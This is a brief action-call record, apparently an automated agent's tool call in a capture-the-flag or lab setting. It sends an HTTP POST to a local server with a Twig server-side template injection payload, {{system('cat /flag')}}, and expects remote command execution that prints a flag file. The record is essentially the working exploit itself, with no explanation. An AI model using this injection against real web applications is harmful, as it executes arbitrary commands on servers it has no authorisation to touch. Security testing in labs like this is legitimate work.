# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response body contains flag{ pattern revealing RCE via Twig system() function","directly_call_identifier":"twig_ssti_rce_cat_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{system('cat /flag')}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8080/"}}
```

